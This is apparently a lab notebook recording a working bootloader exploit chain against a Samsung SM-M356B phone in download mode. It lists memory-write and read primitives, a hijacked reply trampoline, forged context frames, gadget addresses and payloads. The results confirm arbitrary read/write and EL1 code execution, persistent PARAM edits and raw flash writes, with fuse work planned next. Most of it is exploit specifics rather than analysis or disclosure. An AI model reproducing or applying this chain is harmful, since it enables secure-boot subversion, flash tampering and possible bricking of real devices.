# DLEXEC port — hardware test record (SM-M356B, s5e8835)

All tests run against the installed `M356BXXU8DZE3` LK (md5
`0bd6995aab7001e5e8cfa4efea1ccd6c`, runtime base `0xf470f000`, LK slice
`0xf1000` / `0xf4800000`).

Constraints learned the hard way:

* the bootloader serves **one LOKE session per download-mode boot**, then drops
  USB entirely; a probe therefore burns the boot and the test must be the first
  and only client (`work/watch_and_selftest.py`).
* the PIT read path (`FUN_001ae070` case 2) rejects an index `> 0x10` and sends
  500 bytes per index, `0x2000 - i*500` for the last one.

---

## T1 — write primitive + cursor unit + read primitive

Client: `python3 work/m35_exec.py selftest --yes`

Sequence (one session, no probe first):

| # | action | address |
|---|---|---|
| 1 | `enterCompressed` | — |
| 2 | write `M35DLX1!` | `0xc5001000` |
| 3 | write `M35DLX2!` | `0xc5001800` |
| 4 | write `u48(0xc5000000)` to `pitPtr` | `0xf4ef2a46` |
| 5 | `resetCursor`, `command_mode = 1` | `0xf4ef2a12` |
| 6 | read 0x2000 bytes from `0xc5000000` | — |
| 7 | write `u48(0xf4800000)` to `pitPtr` | `0xf4ef2a46` |
| 8 | read 0x80 bytes from `0xf4800000` | — |

Result: **PASS** (2026-11-29).

```
  M1: found at 0xc5001000 (expected 0xc5001000) OK
  M2: found at 0xc5001800 (expected 0xc5001800) OK
```

The follow-up LK read in the same session timed out because once
`command_mode = 1` is set, op 102 returns without a reply; one read per
session only. Not a primitive failure.

### Diagnostic matrix

| observation | meaning |
|---|---|
| M1 at `0xc5001000`, M2 at `0xc5001800`, LK bytes match `sboot.bin[0xf1000:]` | write, cursor, read all correct — proceed to T2 |
| M1 at `0xc5000000` (+0), M2 also at +0 | transfer ignores the worker output cursor; the walk is not the cursor |
| M1 at `+8`, M2 at `+0x10` | walk advances by the raw 8-byte commit, not the declared block length |
| M1 found, LK mismatch | write ok, read pointer/window wrong (`command_mode`/`pitPtr`) |
| nothing found, window all zero | write primitive did not land in DRAM |
| both found, LK matches | **pass** |

---

## T2 — control-flow chain

Run 2026-11-29 with the 28-byte reset payload. Result: **hijack confirmed**;
payload execution still being proven.

After the trigger the device dropped USB and re-enumerated 2.9 s later, and LK
then reported `download failed detected: UL_KEYS` (the scratch partition was
written during the session; this is the normal Samsung interrupted-download
state, recoverable).

A read of `0xe0000000` in the next session returned the forged frame, intact:

| offset | value | meaning |
|---|---|---|
| `0x00` | `0x00000000ffffffff` | error reply `op=-1, ret=0` written into `session+0x40` |
| `0x10` | `0xf481d484` | `x2` = mmu_disable |
| `0xf0` | `0xf4827120` | `x30` = ldp/br gadget |
| `0xf8` | `0xe0010000` | forged stack |
| `0x100` | `0xf481cfac` | ELR = clean_dcache |
| `0x108` | `0x3c5` | SPSR = EL1h, DAIF masked |

That proves `session+0x40` repoint, the error-reply path, the `0xf4c40fa0`
indirection, `x0 = ctxAddr`, and a correct frame reaching `eret`. Whether the
payload ran is unresolved: a watchdog reset and a payload reset look identical
from USB. T2b below settles it.

Uses the confirmed M35 pieces:

| role | address |
|---|---|
| hijack fn pointer (`DAT_00531fa0`) | `0xf4c40fa0` ← `0xf49370e0` |
| hijack `x0` (`session+0x40`) | `0xf4ef2a4e` ← `ctxAddr` |
| CONTEXT_RESTORE | `0xf49370e0` |
| clean_dcache_all | `0xf481cfac` (returns `ret x15`) |
| `ldp x29,x30,[sp],#0x20; autibsp; br x2` | `0xf4827120` |
| mmu_disable | `0xf481d484` (clears SCTLR_ELx.M\|C, `isb; ret`) |
| staging base | `0xc5000000` |
| context / stack | `0xe0000000` / `0xe0010000` |

Forge the frame exactly as dlexec's `buildContext()` (verified instruction-level
identical to `0xf49448e0`):

```
0x08 x1=0        0x10 x2=mmu_disable   0x40 x8=0     0x98 x19=0
0xf0 x30=ldpBrX2 0xf8 sp=mmuoffStack   0x100 elr=clean_dcache
0x108 spsr=0x3c5
```

Trigger: `cmd(101, 9)` (error reply). Both `FUN_001008bc` → `0xf4c40fa0` and
`FUN_001008d0` → `0xf4c40fa8` fire on the error reply, so either trampoline
works; `+0xfa0` fires first with `x0 = *(session+0x40)`.

Proof payload (T2) must be M35-specific. Still to resolve: the s5e8835 reset
register (S25 FE's `0x12863c00` is not applicable) or a PSCI `SYSTEM_RESET`
SMC. Until then, no T2 write is issued.

---

## T3 — KEY2 / fuse

Out of scope until T1 and T2 pass. OTP/SMC addresses for s5e8835 are still
unresolved and must not be guessed.

---

## T2b — payload execution proof

Payload `work/payload_magic_reset_m35.bin`: with the MMU off it stores
`0x1337c0de5a5a5a5a` to physical `0xe1000000`, then writes bit 1 of
`0x11863c00` (LK `reboot_in_bl`) and spins.

After the device re-enumerates, a new session reads `0xe1000000` (0x8):

Result: **PASS** (2026-11-29).

```
read 0xe1000000 0x40
5a5a5a5adec03713 ...
```

`0x1337c0de5a5a5a5a` was present after the reset. The value exists only inside
the payload's instruction stream, never in any host-written buffer, so the
payload executed. The device also reset itself 2.7 s after the trigger
(dmesg `51372.12` -> `51374.82`), confirming the `0x11863c00` write.

This closes the chain end to end on SM-M356B (s5e8835):

```
error reply -> *(0xf4c40fa0) -> CONTEXT_RESTORE (eret)
  -> clean_dcache -> ldp x30,[sp]; br x2 -> mmu_disable -> payload (EL1, MMU off)
```

Arbitrary read, arbitrary write and EL1 code execution are all confirmed on
hardware.

DRAM is proven to survive the reset (the T2 context frame was still intact).

---

## T3 — clearing the stuck "download failed" flag (no flash, no wipe)

Symptom: after an exploit reset mid-session, every boot showed
`DEBORE : download failed detected : UL_KEYS`. Cause: PARAM item 4 (the
download-mode/status word) stays non-zero, and `sbl_check_download()` maps
`item4 >= 1` to mode 6 whenever the reset was not a watchdog/warm reset.

Live values read through the exploit:

| field | address | value |
|---|---|---|
| PARAM item 0 | `0xf4c758b4` | `4` |
| PARAM item 4 | `0xf4c758c4` | `0x641` |
| PARAM item 5 | `0xf4c758cc` | `3` |
| PARAM item 0x11 | `0xf4c758f8` | `0x14` |
| param init flag | `0xf4c75698` | `1` |
| save offset | `0xf4c756a0` | `0x1b800` |
| param header | `0xf4c756b4` | magic `0xcafe0003`, size `0x100` |

### What did not work

* `close` / `process_rqt_close` (op 103 sub 0): its `DOWNLOAD_COMPLETE` branch
  requires `(item4 >> 4 & 0xff) == 0`; `0x641 >> 4 & 0xff == 0x64`, so it
  logs "Download not completed" and refuses.
* Triggering through the **second** reply trampoline (`0xf4c40fa8` /
  `session+0x48`): never reached the function.
* `CONTEXT_RESTORE` alone: it ends with `mov x0,#-1`, so
  `param_set(id=-1, ...)` is a no-op.
* Writing the offset field `0xf4c756a0` (I misread it as a size): it is the
  block-device offset. Never touch it.

### What worked

Call `param_set(4, 0, save=1)` (`FUN_0014f5e0`, `0xf485e5e0`) through the
**first** reply trampoline (`0xf4c40fa0` / `session+0x40`) and a gadget that
reloads `x0` after the register restore:

```
eret -> 0xf482711c   mov x0,x8
                     ldp x29,x30,[sp],#0x20
                     autibsp
                     br x2              ; x2 = param_set
       x8=4, x1=0, x3=1, sp=0xe0100000, [sp+8]=0xf48023fc (reset stub)
```

`param_set` writes item 4 = 0 and saves the whole param image with
`blk_bwrite(dev 0, buf 0xf4c756b4, offset 0x1b800, size 0x23300)`.

Proof the save works: `param_set(0x30, 0xdeadbeef, 1)` left `0xdeadbeef` in
PARAM item `0x30` (`INT_RSVD48`) across the reset.

Result: item 4 cleared, phone rebooted to recovery once, "reboot" from there
booted Android normally.

```
boot_completed=1
flash.locked=1
verifiedbootstate=green
warranty_bit=0
build=BP4A.251205.006.M356BXXU8DZE3   (Android 16)
```

No firmware flash, no factory reset, no fuse change. `UL_KEYS` still contains
the scratch blocks written during the earlier sessions; only a full firmware
flash would restore those bytes, and nothing observed depends on them.

---

## T4 - MMU-off payload execution + block I/O reachability

Chain: `CONTEXT_RESTORE` -> `MMU_DISABLE` (elr) -> `ret` to payload at 0xe0001000.

| run | payload | result |
|-----|---------|--------|
| T4a | `payload_blocktest.bin` | 0xe1000000 = `0x10ad` (entry), +4 = `0x2222` (reached call), +8 = 0 (blk_bread status), +0x10 = `0x0a8454a2` (first word read at 0xfd0000) |
| T4b | `payload_units.bin` | reads at offsets 6, 0xc00, 32384 returned zero-filled data; 0xfd0000 returned `0xaeeca2460a8454a2` |
| T4c | `payload_probe3.bin` | count=1 read + four dumps; results unreliable (DRAM bits changed across reset) |
| T4d | `payload_paramchan.bin` | param_set(0x40,0xcafe0001) did **not** survive: items 0x40-0x49 hold the kernel cmdline string; param_set itself works (item 0x30 still `0xdeadbeef`) |
| T4e | `payload_paramchan2.bin` | results in items 0x31..0x36 (offset-unit discriminator) |

Key facts confirmed: staged DRAM code executes at EL1 with the MMU off; LK
`blk_bread` is callable from it; PARAM is persistent; DRAM is not.

## T5 - block I/O ABI and flash write (hardware)

| run | payload | result |
|-----|---------|--------|
| T5a | `payload_pitscan.bin` | PIT magic at device byte 0x6000 (PIT start 6 x 4096); read at offset 1 == buffer byte 0x200 -> offset unit is 512-byte sectors, count in bytes |
| T5b | `payload_uhcheck.bin` | sector 0x3F400 = `GREENTEA`, sector 0x30 = `0x12349876`, sector 0x18000 = zeros |
| T5c | flashwrite uh.bin -> 0x3F400, 0x47E00 | no error; UH read-back unchanged |
| T5d | flashwrite testpattern.bin -> sector 0x1000, 0x200 | read back `M35-FLASH-WRITE-TEST-...`; 2 single-bit diffs in the DRAM mailbox only |
| T5e | `payload_vread.bin` | mailbox at 0xc5600000 was zeroed: the PIT-read setup clobbers the 0xc5000000 output window, so mailboxes must live outside it (use 0xe0000000) |
| T5f | `payload_cmp.bin` | in-loader byte compare of sector 0x1000 vs embedded pattern, diff count x3 at 0xe0000000 |

Established: `blk_bwrite(buf, lun, sector, count_bytes)` works from the
`mov x0,x8 ; br x4` gadget with the MMU on.  Flash writes are NOT possible from
the MMU-off payload; conversely the fuse SMC does not need the MMU.

## T6 - MMU-off block write is byte-exact

| run | payload | result |
|-----|---------|--------|
| T6a | `payload_blswrite.bin` (no gadget) | marker 0x10ad, `blk_bwrite` status 0, `CurrentEL` = 1 |
| T6b | `payload_verify.bin` | sector 0x1000 reads back `M35-MMUOFF-WRITE-TEST-...` |
| T6c | `payload_cmp2.bin` | in-loader compare vs embedded pattern: **0 differing bytes** (3 copies agree), status 0 |

Conclusions:
* arbitrary-length flash writes work from the MMU-off EL1 payload,
* the single-bit differences seen in earlier read-backs were DRAM mailbox decay,
  not flash errors (the in-loader comparison is the authoritative check),
* the whole port can therefore run in one session with no MMU, no page tables,
  no V3 staging.

Note for later runs: PARAM items 0x31..0x3f are not stable across boots (they
read back as 0), so they must not be used as a result mailbox.
